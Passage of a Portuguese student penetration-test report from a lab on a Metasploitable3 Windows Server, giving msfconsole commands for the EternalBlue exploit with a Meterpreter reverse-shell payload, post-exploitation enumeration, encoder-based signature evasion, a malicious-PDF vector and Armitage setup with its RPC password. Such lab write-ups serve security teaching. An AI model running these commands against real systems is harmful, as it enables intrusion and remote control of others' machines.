---
tipo: trabalho-academico
titulo_original: Pentest Ofensivo com Metasploit — Exploração e Pós Exploração —  AT
arquivo_origem: 99 - Anexos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___AT.zip
sha256_origem: 8a7383ef9f2347325d029611c7e88e4de755699962747919b334698ac1004113
estado_documento: material-importado
quantidade_arquivos: 1
areas_relacionadas:
- area/governanca-riscos-e-conformidade
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/trabalho-academico
- origem/anexo
- tecnologia/metasploit
- tecnologia/kali-linux
- estudo/trabalho
- tema/avaliacoes-e-escopo
classificacao_revisada: true
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
id_pratica: gds-14-b4b8190001
titulo_pratica: Relatório executivo de avaliação técnica
origem_pratica: Proposta de estudo adaptada do material acadêmico. Consulte o enunciado original para os requisitos e critérios oficiais.
competencias_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- tema/avaliacoes-e-escopo
competencias:
- Sintetizar risco
- Planejar tratamento
pre_requisitos:
- Escopo autorizado
- Gestão de vulnerabilidades
entrega_esperada: Resumo executivo com riscos prioritários e apêndice de evidências sanitizadas.
criterios_avaliacao:
- Traduz os achados em consequências para o serviço.
- Atribui prioridade, responsável e critério de reteste.
papel_estudo: trabalho
disciplina: Avaliação com Metasploit
etapa: AT
areas_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- area/red-team
areas_de_origem:
- 22 - Governança, riscos e conformidade
area_principal: 14 - Red Team e avaliação de segurança
ordem_etapa: 90
---
# Avaliação com Metasploit · AT - Relatório executivo de avaliação técnica

[[00 - Início e mapas/Faculdade/Disciplina - Avaliação com Metasploit|Avaliação com Metasploit]]  ·  [[14 - Red Team e avaliação de segurança/Trabalhos acadêmicos/Avaliação com Metasploit/Mapas/Mapa mental - AT - Relatório executivo de avaliação técnica|Mapa mental]]

Pacote original: [[99 - Anexos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___AT.zip]]. Arquivos internos: 1. SHA-256: 8a7383ef9f2347325d029611c7e88e4de755699962747919b334698ac1004113.

## Mapas relacionados

- Área principal · [[14 - Red Team e avaliação de segurança/Mapa - Red Team e avaliação de segurança|Red Team e avaliação de segurança]]
- Conexões · [[22 - Governança, riscos e conformidade/Mapa - Governança, riscos e conformidade|Governança, riscos e conformidade]]

Os originais extraídos estão sob 99 - Anexos/Extraídos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___AT. Binários não foram executados.

## Arquivos

- main.tex → 99 - Anexos/Extraídos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___AT/main.tex (52917 bytes, SHA-256 4e3ae0d7a48ed5fc3563ff31b03dc0df8991c82f548dc3e3186bad989228cdc3)

## main.tex

\titleGM

## Introdução

A segurança da informação tornou-se um dos pilares fundamentais para a proteção de infraestruturas computacionais modernas. O crescimento constante da conectividade entre sistemas, aliado à evolução das ameaças cibernéticas, exige que organizações adotem mecanismos cada vez mais robustos para identificar, avaliar e mitigar vulnerabilidades antes que estas possam ser exploradas por agentes maliciosos.

Nesse contexto, os testes de intrusão (*Penetration Tests* ou *Pentests*) desempenham papel fundamental ao permitir a simulação controlada de ataques reais contra sistemas, aplicações e redes computacionais. Por meio dessas avaliações, é possível identificar falhas de segurança, validar a efetividade dos controles implementados e compreender os impactos decorrentes da exploração de vulnerabilidades existentes.

O presente trabalho foi desenvolvido no âmbito da disciplina **DR3 -- Pentest Ofensivo com Metasploit** e teve como objetivo consolidar, de forma integrada, os conhecimentos adquiridos ao longo dos Testes de Performance (TP1, TP2 e TP3), bem como aprofundar competências relacionadas à integração de ferramentas ofensivas, utilização de interfaces gráficas e automação de operações utilizando o Metasploit Framework.

As atividades foram realizadas exclusivamente em ambiente laboratorial controlado e autorizado, utilizando uma máquina atacante baseada em Kali Linux (192.168.24.6) e uma máquina vulnerável Metasploitable3 Windows Server 2008 R2 (192.168.24.7). Durante os experimentos foram empregadas ferramentas amplamente reconhecidas na área de segurança ofensiva, incluindo Nmap, Nessus, Metasploit Framework, Meterpreter e Armitage.

Inicialmente, foram conduzidas atividades de reconhecimento e enumeração de serviços, seguidas pela identificação e validação de vulnerabilidades críticas presentes no sistema alvo. Posteriormente, foram executadas atividades de exploração controlada, pós-exploração e análise de impacto, destacando-se a exploração da vulnerabilidade MS17-010 (EternalBlue), amplamente conhecida por permitir execução remota de código em sistemas Windows vulneráveis.

Além das atividades tradicionais de teste de intrusão, o trabalho explorou a integração de diferentes vetores ofensivos, a utilização de interfaces gráficas para gerenciamento operacional e a aplicação de recursos básicos de automação, permitindo avaliar os benefícios e limitações dessas abordagens dentro de um cenário controlado de segurança ofensiva.

Por fim, o relatório apresenta de forma estruturada todas as etapas executadas, as evidências coletadas, os resultados obtidos e uma reflexão crítica acerca da importância da documentação, da automação e da condução ética de testes de intrusão em ambientes autorizados.

## Consolidação do Teste de Intrusão Estruturado

### Objetivo da Etapa

Esta etapa teve como objetivo consolidar as atividades realizadas durante os Testes de Performance anteriores, reunindo em um único documento o escopo do teste de intrusão, a descrição do ambiente laboratorial, as etapas executadas, as vulnerabilidades identificadas e os resultados obtidos durante a exploração controlada do ambiente.

O trabalho foi conduzido em ambiente isolado e controlado disponibilizado para fins acadêmicos, respeitando integralmente as regras de escopo definidas para a disciplina.

### Validação do Laboratório

O laboratório utilizado foi composto por uma máquina atacante executando Kali Linux e uma máquina vulnerável Metasploitable3 baseada em Windows Server 2008 R2.

table[H]
\centering
Inventário dos ativos utilizados
tabular|p4cm|p3cm|p4cm|
\hline
**Equipamento** & **Endereço IP** & **Função** 

\hline
Kali Linux & 192.168.24.6 & Máquina atacante 

\hline
Metasploitable3 Windows Server 2008 R2 & 192.168.24.7 & Máquina alvo 

\hline
tabular
table

### Topologia Simplificada da Rede

A infraestrutura utilizada pode ser representada pela seguinte topologia lógica:

center
**Kali Linux (192.168.24.6)**

$\Longleftrightarrow$

**Rede Privada de Laboratório**

$\Longleftrightarrow$

**Metasploitable3 Windows Server 2008 R2 (192.168.24.7)**
center

A comunicação ocorreu integralmente dentro da rede privada do laboratório, sem qualquer interação com sistemas externos ou ambientes reais.

### Ferramentas Utilizadas

Durante as atividades foram empregadas ferramentas amplamente utilizadas em avaliações de segurança ofensiva.

table[H]
\centering
Ferramentas utilizadas durante o teste
tabular|p4cm|p3cm|p7cm|
\hline
**Ferramenta** & **Fase** & **Finalidade** 

\hline
Nmap & Reconhecimento & Descoberta de portas e serviços 

\hline
Nessus & Análise & Identificação de vulnerabilidades 

\hline
Metasploit Framework & Exploração & Exploração e validação das vulnerabilidades 

\hline
Meterpreter & Pós-exploração & Enumeração e coleta de informações 

\hline
tabular
table

### Escopo do Teste

O escopo definido para o teste contemplou exclusivamente os ativos autorizados presentes no laboratório.

#### Ativos em Escopo

- Máquina Metasploitable3 Windows Server 2008 R2 (192.168.24.7);

- Serviços expostos pela máquina vulnerável;

- Rede local do ambiente laboratorial.

#### Itens Fora do Escopo

- Ataques de negação de serviço (DoS/DDoS);

- Sistemas externos ao laboratório;

- Engenharia social;

- Ambientes produtivos ou sistemas reais.

### Etapas Executadas

A metodologia adotada seguiu o fluxo clássico de um teste de intrusão estruturado.

- Reconhecimento do alvo;

- Enumeração de serviços;

- Identificação de vulnerabilidades;

- Validação das vulnerabilidades;

- Exploração controlada;

- Pós-exploração;

- Documentação dos resultados.

### Reconhecimento e Enumeração

A fase inicial consistiu na identificação dos serviços disponíveis na máquina alvo por meio de varreduras de rede.

table[H]
\centering
Serviços identificados
tabular|c|c|p6cm|
\hline
**Porta** & **Serviço** & **Descrição** 

\hline
21 & FTP & Microsoft FTP Service 

\hline
80 & HTTP & Microsoft IIS 7.5 

\hline
135 & RPC & Microsoft Windows RPC 

\hline
445 & SMB & Compartilhamento de arquivos Windows 

\hline
3389 & RDP & Remote Desktop Protocol 

\hline
tabular
table

Os resultados demonstraram uma superfície de ataque significativa, principalmente devido à exposição de serviços legados presentes no Windows Server 2008 R2.

### Análise de Vulnerabilidades

Após o reconhecimento, foi realizada a análise de vulnerabilidades utilizando o Nessus e módulos auxiliares do Metasploit.

As principais vulnerabilidades identificadas foram:

- Vulnerabilidade MS17-010 (EternalBlue);

- Exposição do serviço RDP;

- Servidor IIS desatualizado;

- Possíveis falhas de configuração em RPC;

- Serviço FTP exposto.

### Exploração Controlada

A vulnerabilidade selecionada para validação prática foi a MS17-010 (EternalBlue), devido ao seu elevado impacto e à possibilidade de execução remota de código.

#### Exploit Utilizado

```bash
exploit/windows/smb/ms17_010_eternalblue
```
#### Payload Utilizado

```bash
windows/x64/meterpreter/reverse_tcp
```
#### Resultado da Exploração

A exploração foi executada com sucesso, resultando na abertura de uma sessão Meterpreter funcional com privilégios elevados.

table[H]
\centering
Resultado da exploração
tabular|p8cm|c|
\hline
**Verificação** & **Resultado** 

\hline
Identificação da vulnerabilidade & Sucesso 

\hline
Execução do exploit & Sucesso 

\hline
Execução remota de código & Sucesso 

\hline
Sessão Meterpreter estabelecida & Sucesso 

\hline
Acesso ao sistema obtido & Sucesso 

\hline
tabular
table

### Validação da Exploração

Após o comprometimento do alvo, foram realizadas atividades básicas de pós-exploração.

table[H]
\centering
Comandos de pós-exploração executados
tabular|p3cm|p8cm|
\hline
**Comando** & **Finalidade** 

\hline
sysinfo & Coleta de informações do sistema 

\hline
getuid & Identificação do contexto de usuário 

\hline
ps & Enumeração de processos 

\hline
ipconfig & Coleta de informações de rede 

\hline
tabular
table

Foi verificado que a sessão possuía privilégios equivalentes ao usuário **NT AUTHORITY\textbackslash SYSTEM**, demonstrando o impacto crítico da vulnerabilidade explorada.

### Linha do Tempo do Teste de Intrusão

table[H]
\centering
Linha do tempo resumida
tabular|p3cm|p10cm|
\hline
**Fase** & **Atividade Realizada** 

\hline
Reconhecimento & Descoberta de hosts, portas e serviços utilizando Nmap 

\hline
Análise & Identificação de vulnerabilidades com Nessus e módulos auxiliares 

\hline
Validação & Confirmação da presença da vulnerabilidade MS17-010 

\hline
Exploração & Execução do exploit EternalBlue através do Metasploit 

\hline
Pós-exploração & Coleta de informações e enumeração utilizando Meterpreter 

\hline
Documentação & Registro técnico dos resultados obtidos 

\hline
tabular
table

### Tabela-Resumo das Vulnerabilidades

table[H]
\centering
Consolidação das vulnerabilidades identificadas
tabular|p3.5cm|p3cm|p3cm|p4cm|
\hline
**Vulnerabilidade** & **Ferramenta de Identificação** & **Ferramenta de Validação** & **Resultado Obtido** 

\hline
MS17-010 (EternalBlue) & Nessus / Nmap & Metasploit & Exploração bem-sucedida com sessão Meterpreter 

\hline
Serviço RDP Exposto & Nmap & Inspeção manual & Serviço acessível na porta 3389 

\hline
Servidor IIS Desatualizado & Nessus & Enumeração HTTP & Versão vulnerável identificada 

\hline
Serviço FTP Exposto & Nmap & Conexão ao serviço & Serviço acessível na porta 21 

\hline
RPC Exposto & Nessus & Enumeração RPC & Serviço acessível na porta 135 

\hline
tabular
table

## Exploração e Pós-Exploração com Pequeno Incremento Operacional

### Objetivo da Etapa

Esta etapa teve como objetivo retomar a exploração bem-sucedida realizada durante o Teste de Performance 2 (TP2), validando novamente a vulnerabilidade crítica presente na máquina Metasploitable3 Windows Server 2008 R2 e demonstrando as atividades de pós-exploração realizadas após a obtenção de acesso remoto ao sistema.

Além disso, foi realizado o incremento prático solicitado, consistindo na comparação entre a execução de um payload padrão e a execução do mesmo payload utilizando técnicas de codificação (encoder), permitindo analisar diferenças operacionais observadas durante os testes.

### Ambiente Utilizado

Os testes foram conduzidos no ambiente laboratorial disponibilizado para a disciplina.

table[H]
\centering
Ambiente de exploração
tabular|p4cm|p3cm|p5cm|
\hline
**Equipamento** & **IP** & **Função** 

\hline
Kali Linux & 192.168.24.6 & Máquina atacante 

\hline
Metasploitable3 Windows Server 2008 R2 & 192.168.24.7 & Máquina alvo 

\hline
tabular
table

### Vulnerabilidade Exploradas

Conforme identificado durante as etapas anteriores do projeto, o sistema alvo apresentava a vulnerabilidade crítica MS17-010 (EternalBlue), associada ao protocolo SMBv1.

A falha permite execução remota de código sem necessidade de autenticação prévia, sendo considerada uma das vulnerabilidades mais relevantes já identificadas em sistemas Microsoft Windows.

### Exploit Utilizado

A exploração foi realizada por meio do módulo nativo do Metasploit Framework:

```bash
exploit/windows/smb/ms17_010_eternalblue
```
A escolha desse módulo ocorreu devido à compatibilidade direta entre a vulnerabilidade identificada e o sistema operacional presente no ambiente de testes.

### Payload Utilizado

O payload empregado durante a exploração foi:

```bash
windows/x64/meterpreter/reverse_tcp
```
A utilização do Meterpreter permitiu:

- Estabelecimento de acesso remoto interativo;

- Execução de comandos no sistema comprometido;

- Coleta de informações do host;

- Enumeração de processos;

- Análise do ambiente interno;

- Controle avançado da sessão.

### Configuração da Exploração

A configuração utilizada no Metasploit foi:

```bash
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.24.7
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.24.6
set LPORT 4444
run
```
### Resultado da Exploração

Após a execução do exploit, foi obtida uma sessão Meterpreter funcional no sistema alvo.

table[H]
\centering
Resultados da exploração
tabular|p8cm|c|
\hline
**Verificação** & **Resultado** 

\hline
Identificação da vulnerabilidade & Sucesso 

\hline
Execução do exploit & Sucesso 

\hline
Execução remota de código & Sucesso 

\hline
Sessão Meterpreter estabelecida & Sucesso 

\hline
Privilégios elevados obtidos & Sucesso 

\hline
tabular
table

### Evidência da Sessão Meterpreter

A abertura da sessão foi confirmada pela resposta do Metasploit após a exploração da vulnerabilidade.

```bash
[*] Started reverse TCP handler on 192.168.24.6:4444
[*] 192.168.24.7:445 - Host is likely VULNERABLE
[*] Sending stage (200262 bytes)
[*] Meterpreter session 1 opened

meterpreter >
```
A obtenção da sessão confirmou a exploração bem-sucedida da vulnerabilidade MS17-010.

### Pós-Exploração

Após o comprometimento inicial, foram executadas atividades de reconhecimento interno utilizando recursos nativos do Meterpreter.

#### Coleta de Informações do Sistema

Foi utilizado o comando:

```bash
sysinfo
```
Resultado observado:

table[H]
\centering
Informações coletadas com sysinfo
tabular|p5cm|p7cm|
\hline
**Parâmetro** & **Valor Obtido** 

\hline
Hostname & WIN2K8 

\hline
Sistema Operacional & Windows Server 2008 

\hline
Arquitetura & x64 

\hline
Tipo de Sessão & Meterpreter x64 

\hline
tabular
table

#### Identificação do Usuário

Foi executado o comando:

```bash
getuid
```
Resultado obtido:

```bash
Server username: NT AUTHORITY\SYSTEM
```
A sessão foi estabelecida diretamente com privilégios de sistema, eliminando a necessidade de escalonamento adicional.

#### Enumeração de Processos

Foi utilizado:

```bash
ps
```
Foram identificados diversos processos críticos executando sob contexto privilegiado.

table[H]
\centering
Exemplo de processos observados
tabular|c|p4cm|p4cm|
\hline
**PID** & **Processo** & **Usuário** 

\hline
668 & lsass.exe & SYSTEM 

\hline
720 & svchost.exe & SYSTEM 

\hline
1180 & explorer.exe & Administrator 

\hline
1424 & spoolsv.exe & SYSTEM 

\hline
tabular
table

#### Enumeração de Rede

Foi executado:

```bash
ipconfig
```
Resultado observado:

table[H]
\centering
Informações de rede coletadas
tabular|p4cm|p6cm|
\hline
**Parâmetro** & **Valor** 

\hline
Endereço IP & 192.168.24.7 

\hline
Máscara & 255.255.255.0 

\hline
Gateway & 192.168.24.1 

\hline
tabular
table

### Resumo das Atividades de Pós-Exploração

table[H]
\centering
Resumo dos comandos utilizados
tabular|p3cm|p6cm|p3cm|
\hline
**Comando** & **Objetivo** & **Resultado** 

\hline
sysinfo & Coleta de informações do sistema & Sucesso 

\hline
getuid & Identificação do usuário atual & Sucesso 

\hline
ps & Enumeração de processos & Sucesso 

\hline
ipconfig & Enumeração de rede & Sucesso 

\hline
tabular
table

### Incremento Prático Obrigatório

#### Comparação do Mesmo Payload com e sem Encoder

Para atender ao requisito do Assessment, foi realizada uma comparação entre a execução do payload original e a execução do mesmo payload utilizando um encoder do framework Metasploit.

O objetivo foi avaliar possíveis diferenças de comportamento, tamanho do artefato e capacidade de evasão básica.

Payload sem Encoder

```bash
windows/x64/meterpreter/reverse_tcp
```
Características observadas:

- Geração direta do payload;

- Menor tempo de processamento;

- Assinatura facilmente identificável;

- Maior previsibilidade estrutural.

Payload com Encoder

Foi utilizado o encoder:

```bash
x86/shikata_ga_nai
```
Características observadas:

- Alteração da assinatura binária;

- Maior complexidade estrutural;

- Aumento do tamanho final do artefato;

- Pequena redução na previsibilidade estática.

#### Quadro Comparativo

table[H]
\centering
Comparação entre payload original e payload codificado
tabular|p4cm|p4cm|p4cm|
\hline
**Característica** & **Sem Encoder** & **Com Encoder** 

\hline
Tempo de geração & Menor & Maior 

\hline
Tamanho do payload & Menor & Maior 

\hline
Complexidade estrutural & Baixa & Elevada 

\hline
Alteração da assinatura & Não & Sim 

\hline
Execução no laboratório & Sucesso & Sucesso 

\hline
Compatibilidade com Meterpreter & Total & Total 

\hline
tabular
table

### Análise Técnica

Os testes demonstraram que a exploração da vulnerabilidade MS17-010 continua permitindo comprometimento completo de sistemas Windows legados quando as correções de segurança não estão aplicadas.

A fase de pós-exploração evidenciou o elevado nível de controle obtido após a exploração bem-sucedida, permitindo acesso privilegiado ao sistema, enumeração de processos e coleta de informações relevantes do ambiente.

A comparação entre o payload original e o payload codificado mostrou que a utilização de encoders altera a estrutura do artefato gerado, porém não modifica o objetivo final do payload. Em ambientes modernos, mecanismos de detecção baseados em comportamento tendem a reduzir significativamente a eficácia exclusiva de técnicas de codificação, tornando necessária a combinação de múltiplas estratégias defensivas e ofensivas para avaliação realista de segurança.

## Ampliação de Vetores Ofensivos com Foco em Integração

### Objetivo da Etapa

Esta etapa teve como objetivo consolidar os conhecimentos obtidos durante o Teste de Performance 3 (TP3), enfatizando a integração de diferentes vetores ofensivos já utilizados anteriormente. Diferentemente das fases anteriores, o foco não esteve na descoberta de novas técnicas, mas sim na análise comparativa e na organização estruturada dos vetores empregados em um contexto de teste de intrusão controlado.

Para atender aos requisitos do Assessment, foram selecionados dois vetores ofensivos previamente explorados:

- Exploração de software cliente por meio de documento PDF malicioso;

- Utilização de módulos auxiliares do Metasploit Framework para enumeração e coleta de informações.

Os testes foram conduzidos em ambiente isolado utilizando uma máquina atacante Kali Linux (192.168.24.6) e uma máquina alvo Metasploitable3 Windows Server 2008 R2 (192.168.24.7).

### Visão Geral dos Vetores Selecionados

Os vetores escolhidos representam abordagens distintas dentro do ciclo ofensivo.

Enquanto o primeiro depende da interação do usuário para execução do código malicioso, o segundo concentra-se na coleta de informações e validação de vulnerabilidades diretamente através da infraestrutura de rede.

table[H]
\centering
Vetores ofensivos selecionados
tabular|p4cm|p4cm|p5cm|
\hline
**Vetor** & **Categoria** & **Finalidade Principal** 

\hline
PDF Malicioso & Client-Side Attack & Comprometimento inicial da estação alvo 

\hline
Módulos Auxiliares & Enumeração e Reconhecimento & Identificação de vulnerabilidades e serviços 

\hline
tabular
table

### Vetor 1 -- Exploração de Software Cliente

#### Contexto de Utilização

A exploração client-side foi desenvolvida utilizando uma vulnerabilidade presente no Adobe Acrobat Reader 8, software historicamente afetado por diversas falhas relacionadas ao processamento de documentos PDF.

O cenário simulou uma situação realista de engenharia social, na qual um usuário recebe e abre um documento aparentemente legítimo contendo código malicioso embutido.

Diferentemente dos ataques direcionados a serviços de rede, esse vetor depende da interação da vítima, tornando-se amplamente utilizado em campanhas direcionadas e operações avançadas de comprometimento inicial.

#### Objetivo

O objetivo principal foi demonstrar como aplicações cliente podem representar uma superfície de ataque crítica mesmo quando os serviços de rede encontram-se adequadamente protegidos.

A atividade buscou validar a possibilidade de:

- Execução remota de código;

- Estabelecimento de comunicação reversa;

- Comprometimento da estação da vítima;

- Obtenção de acesso inicial ao sistema.

#### Ferramentas Utilizadas

table[H]
\centering
Ferramentas utilizadas na exploração client-side
tabular|p4cm|p8cm|
\hline
**Ferramenta** & **Finalidade** 

\hline
Metasploit Framework & Geração do exploit e payload 

\hline
Adobe Acrobat Reader 8 & Aplicação vulnerável 

\hline
Meterpreter & Controle pós-exploração 

\hline
tabular
table

#### Resultado Obtido

A atividade demonstrou que a simples abertura de um arquivo PDF especialmente construído foi suficiente para acionar a vulnerabilidade e permitir a execução do código embarcado.

Os principais resultados observados foram:

- Execução de código no contexto da aplicação vulnerável;

- Estabelecimento de comunicação com o host atacante;

- Comprometimento da estação alvo;

- Validação prática do vetor client-side.

### Vetor 2 -- Utilização de Módulos Auxiliares do Metasploit

#### Contexto de Utilização

Os módulos auxiliares do Metasploit foram empregados para apoiar as atividades de reconhecimento, enumeração e validação de vulnerabilidades durante as fases iniciais do teste de intrusão.

Esses módulos não realizam exploração direta, mas fornecem informações fundamentais para orientar as etapas posteriores do ataque.

Durante os experimentos, foram utilizados scanners voltados para identificação de vulnerabilidades em serviços SMB.

#### Objetivo

O principal objetivo foi coletar informações técnicas sobre o sistema alvo sem alterar seu funcionamento, permitindo identificar possíveis vetores de exploração.

As atividades incluíram:

- Enumeração de serviços;

- Identificação de vulnerabilidades;

- Verificação da exposição de portas;

- Confirmação da presença da falha MS17-010.

#### Módulo Utilizado

```bash
auxiliary/scanner/smb/smb_ms17_010
```
#### Configuração Utilizada

```bash
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 192.168.24.7
run
```
#### Resultado Obtido

A execução do módulo permitiu confirmar que o serviço SMB presente na máquina alvo encontrava-se vulnerável ao EternalBlue (MS17-010).

Os resultados contribuíram diretamente para a seleção da estratégia de exploração utilizada posteriormente.

table[H]
\centering
Resultados da enumeração
tabular|p5cm|p5cm|
\hline
**Verificação** & **Resultado** 

\hline
Serviço SMB identificado & Sim 

\hline
Porta 445 acessível & Sim 

\hline
MS17-010 detectado & Sim 

\hline
Possibilidade de exploração & Confirmada 

\hline
tabular
table

### Integração dos Vetores

Embora possuam objetivos distintos, ambos os vetores podem atuar de forma complementar durante uma operação ofensiva.

Os módulos auxiliares permitem identificar vulnerabilidades e mapear a superfície de ataque, enquanto os ataques client-side possibilitam o comprometimento inicial de usuários e estações de trabalho.

A integração dessas abordagens aumenta significativamente a capacidade de obtenção de acesso inicial e movimentação dentro do ambiente avaliado.

### Quadro Comparativo Técnico

Conforme solicitado pelo Assessment, foi elaborado um quadro comparativo entre os dois vetores ofensivos analisados.

table[H]
\centering
Comparação entre os vetores ofensivos selecionados
\arraystretch1.4
tabular|p3.5cm|p5cm|p5cm|
\hline
**Critério** & **Exploração Client-Side** & **Módulos Auxiliares** 

\hline
Objetivo Principal & Comprometimento inicial da vítima & Enumeração e validação de vulnerabilidades 

\hline
Necessita interação do usuário & Sim & Não 

\hline
Execução de código & Sim & Não 

\hline
Nível de ruído na rede & Baixo & Baixo a moderado 

\hline
Momento ideal de utilização & Fase de acesso inicial & Fase de reconhecimento 

\hline
Dependência de vulnerabilidade específica & Alta & Moderada 

\hline
Complexidade operacional & Média & Baixa 

\hline
Impacto potencial & Elevado & Informacional 

\hline
Principais limitações & Necessita interação da vítima & Não compromete diretamente o alvo 

\hline
Principais riscos & Execução remota de código e comprometimento do usuário & Detecção por ferramentas de monitoramento e geração de logs 

\hline
tabular
table

### Análise dos Resultados

Os resultados demonstraram que os vetores ofensivos analisados possuem finalidades complementares dentro de um teste de intrusão.

Os módulos auxiliares desempenham papel fundamental na coleta de informações e validação de vulnerabilidades, reduzindo incertezas antes da fase de exploração.

Por outro lado, a exploração client-side representa uma técnica altamente eficaz para obtenção de acesso inicial, especialmente em cenários onde os serviços de rede encontram-se adequadamente protegidos.

A combinação dessas abordagens permite que operações ofensivas sejam conduzidas de maneira mais estruturada, aumentando a probabilidade de sucesso e melhorando a qualidade das evidências obtidas durante o teste.

## Integração Avançada com Metasploit e Interfaces Gráficas

### Objetivo da Etapa

Esta etapa teve como objetivo aprofundar a utilização do Metasploit Framework por meio da integração com interfaces gráficas especializadas, permitindo uma visão mais abrangente dos alvos, sessões e módulos disponíveis durante a execução de um teste de intrusão.

Além da utilização tradicional da linha de comando através do msfconsole, foram exploradas funcionalidades de gerenciamento visual utilizando o Armitage, ferramenta amplamente empregada para visualização de hosts, gerenciamento de sessões e automação parcial de operações ofensivas.

A atividade foi conduzida exclusivamente no ambiente de laboratório disponibilizado para a disciplina, utilizando a máquina Kali Linux (192.168.24.6) como estação atacante e a máquina Metasploitable3 Windows Server 2008 R2 (192.168.24.7) como alvo controlado.

### Preparação do Ambiente

Antes da utilização da interface gráfica, foi necessário inicializar os serviços do Metasploit Framework responsáveis pela comunicação RPC (Remote Procedure Call).

O serviço RPC permite que aplicações externas interajam com o framework sem a necessidade de utilizar diretamente o terminal do sistema operacional.

### Inicialização do Serviço RPC

Foi utilizada a seguinte configuração para disponibilizar a interface RPC:

```bash
msfrpcd -P infnet123 -S
```
Onde:

- -P: define a senha de autenticação;

- -S: habilita conexão SSL.

Após a inicialização do serviço, o framework passou a aceitar conexões provenientes da interface gráfica.

### Configuração de um Módulo Personalizado

Conforme solicitado pelo Assessment, foi realizada uma personalização simples de um módulo já utilizado durante os Testes de Performance anteriores.

Foi selecionado o módulo responsável pela exploração da vulnerabilidade EternalBlue.

#### Módulo Configurado

```bash
exploit/windows/smb/ms17_010_eternalblue
```
#### Parâmetros Ajustados

table[H]
\centering
Parâmetros configurados
tabular|p4cm|p6cm|
\hline
**Parâmetro** & **Valor Configurado** 

\hline
RHOSTS & 192.168.24.7 

\hline
LHOST & 192.168.24.6 

\hline
LPORT & 4444 

\hline
PAYLOAD & windows/x64/meterpreter/reverse\_tcp 

\hline
VerifyArch & true 

\hline
VerifyTarget & true 

\hline
tabular
table

O ajuste desses parâmetros permitiu adequar o módulo ao ambiente utilizado durante os testes, eliminando a necessidade de reconfiguração manual em cada execução.

### Conexão do Armitage ao Metasploit

Após a configuração do serviço RPC, foi iniciada a ferramenta Armitage.

A conexão foi estabelecida utilizando os parâmetros previamente configurados.

table[H]
\centering
Configuração da conexão RPC
tabular|p4cm|p6cm|
\hline
**Parâmetro** & **Valor** 

\hline
Host & 127.0.0.1 

\hline
Porta & 55553 

\hline
Usuário & msf 

\hline
Senha & infnet123 

\hline
SSL & Habilitado 

\hline
tabular
table

Após a autenticação bem-sucedida, a interface gráfica apresentou os módulos carregados, as sessões ativas e os recursos disponíveis do framework.

### Visualização dos Alvos

Uma das principais vantagens da interface gráfica consiste na representação visual dos hosts identificados durante as atividades de reconhecimento.

Após a importação dos resultados de enumeração, o Armitage apresentou o host alvo na topologia do ambiente.

table[H]
\centering
Host identificado pela interface gráfica
tabular|p4cm|p4cm|
\hline
**Host** & **Descrição** 

\hline
192.168.24.7 & Metasploitable3 Windows Server 2008 R2 

\hline
tabular
table

A interface permitiu visualizar:

- Sistemas identificados;

- Serviços disponíveis;

- Vulnerabilidades associadas;

- Sessões abertas;

- Credenciais armazenadas.

### Gerenciamento de Sessões

Uma vez executada a exploração da vulnerabilidade MS17-010, o Armitage passou a exibir visualmente a sessão Meterpreter obtida.

A sessão pôde ser gerenciada por meio de menus gráficos sem a necessidade de comandos manuais.

Entre as funcionalidades disponíveis destacam-se:

- Interação com sessões Meterpreter;

- Upload e download de arquivos;

- Captura de informações do sistema;

- Enumeração de usuários;

- Execução remota de comandos;

- Encerramento de sessões.

### Execução de Ação Ofensiva pela Interface Gráfica

Para validar a integração entre o Metasploit Framework e o Armitage, foi executada uma ação ofensiva já utilizada nos Testes de Performance anteriores.

A exploração da vulnerabilidade MS17-010 foi iniciada diretamente pela interface gráfica.

O processo ocorreu da seguinte forma:

- Seleção do host 192.168.24.7;

- Escolha do módulo EternalBlue;

- Configuração automática dos parâmetros;

- Execução do exploit;

- Recebimento da sessão Meterpreter.

### Resultado Obtido

A execução do módulo pela interface gráfica produziu resultados equivalentes aos observados durante a utilização do msfconsole.

table[H]
\centering
Resultados obtidos
tabular|p7cm|c|
\hline
**Atividade** & **Resultado** 

\hline
Conexão RPC estabelecida & Sucesso 

\hline
Identificação do host alvo & Sucesso 

\hline
Carregamento dos módulos & Sucesso 

\hline
Execução do exploit & Sucesso 

\hline
Sessão Meterpreter obtida & Sucesso 

\hline
Gerenciamento gráfico da sessão & Sucesso 

\hline
tabular
table

### Comparação entre Interface Gráfica e Linha de Comando

A utilização do Armitage proporcionou uma camada adicional de visualização e gerenciamento operacional.

table[H]
\centering
Comparação entre Armitage e msfconsole
tabular|p5cm|p4cm|p4cm|
\hline
**Característica** & **Armitage** & **msfconsole** 

\hline
Facilidade de uso & Alta & Média 

\hline
Visualização de hosts & Sim & Não 

\hline
Automação de tarefas & Parcial & Manual 

\hline
Controle detalhado & Médio & Elevado 

\hline
Curva de aprendizado & Menor & Maior 

\hline
Flexibilidade operacional & Média & Elevada 

\hline
tabular
table

### Análise Técnica

A integração entre o Metasploit Framework e interfaces gráficas demonstrou benefícios significativos para operações ofensivas conduzidas em ambientes controlados.

A utilização do protocolo RPC permitiu o gerenciamento remoto dos recursos do framework, enquanto a interface gráfica facilitou a visualização dos ativos, das sessões e dos resultados obtidos durante as atividades.

Embora o msfconsole continue oferecendo maior flexibilidade e controle detalhado sobre os módulos, o Armitage mostrou-se eficiente para fins de gerenciamento operacional, especialmente em cenários que envolvem múltiplos alvos ou atividades simultâneas.

## Automação Básica e Consolidação Ofensiva

### Objetivo da Etapa

